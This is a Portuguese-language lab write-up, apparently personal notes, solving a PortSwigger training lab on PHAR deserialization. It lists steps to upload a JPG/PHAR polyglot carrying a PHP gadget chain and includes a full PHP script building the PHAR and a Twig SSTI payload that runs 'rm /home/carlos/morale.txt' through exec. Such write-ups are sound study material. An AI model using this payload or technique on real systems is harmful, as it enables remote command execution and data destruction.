# Lab 10 — Using PHAR Deserialization to Deploy a Custom Gadget Chain

**Nível:** Expert  
**URL:** https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-using-phar-deserialization-to-deploy-a-custom-gadget-chain  
**Categoria:** Insecure Deserialization

## Objetivo
Criar um arquivo PHAR poliglota (JPG+PHAR) com gadget chain que executa SSTI no Twig para deletar o arquivo de carlos, sem usar `unserialize()` explicitamente.

## Vulnerabilidade
O site carrega avatares via `avatar.php?avatar=wiener`. O wrapper PHP `phar://` força a desserialização dos metadados do arquivo PHAR ao ser referenciado por qualquer função de sistema de arquivos (`file_exists`, `fopen`, etc.). Combinando isso com SSTI no template engine Twig presente no código da aplicação, é possível executar comandos arbitrários.

## Passos para resolver
1. Faça login com `wiener:peter`
2. Acesse `/cgi-bin` — índice de arquivos expõe `Blog.php` e `CustomTemplate.php`
3. Baixe os fontes via extensão `~`: `/cgi-bin/Blog.php~` e `/cgi-bin/CustomTemplate.php~`
4. Analise a cadeia de gadgets: `CustomTemplate.$template_file_path` = objeto `Blog`; `Blog.$desc` = payload SSTI Twig; `file_exists($lockFilePath)` dispara a cadeia
5. Crie script PHP para serializar a gadget chain e gerar o arquivo PHAR
6. Execute: `php -d phar.readonly=0 criar_phar.php`
7. Crie um poliglota PHAR/JPG
8. Faça upload do arquivo `.jpg` malicioso como avatar
9. No Repeater, modifique a requisição de carregamento do avatar: `GET /cgi-bin/avatar.php?avatar=phar://wiener`
10. O wrapper `phar://` desserializa os metadados automaticamente, disparando a gadget chain

## Payload
Payload SSTI Twig (no campo `Blog.$desc`):
```
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("rm /home/carlos/morale.txt")}}
```

Script PHP para criar o PHAR:
```php
<?php
class CustomTemplate {}
class Blog {}

$object = new CustomTemplate;
$blog = new Blog;
$blog->desc = '{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("rm /home/carlos/morale.txt")}}';
$blog->user = 'user';
$object->template_file_path = $blog;

// Criar PHAR com esses metadados
$phar = new Phar('exploit.phar');
$phar->startBuffering();
$phar->addFromString('test.txt', 'test');
$phar->setStub("<?php __HALT_COMPILER(); ?>");
$phar->setMetadata($object);
$phar->stopBuffering();
?>
```

Execução: `php -d phar.readonly=0 criar_phar.php`

## Por que funciona
O PHP desserializa automaticamente os metadados de um arquivo PHAR quando qualquer função de sistema de arquivos (`file_exists`, `fopen`, `is_file`, etc.) é chamada com um caminho usando o wrapper `phar://`. O arquivo PHAR é disfarçado como JPG (poliglota) para passar a validação de upload de imagem. Os metadados contêm o objeto `CustomTemplate` com `template_file_path` apontando para um objeto `Blog` cujo campo `desc` contém o payload SSTI Twig. Quando o `file_exists()` é chamado internamente na aplicação com o caminho `phar://wiener`, os metadados são desserializados, a gadget chain é ativada e o Twig executa o comando via `registerUndefinedFilterCallback("exec")` e `getFilter("rm ...")`.
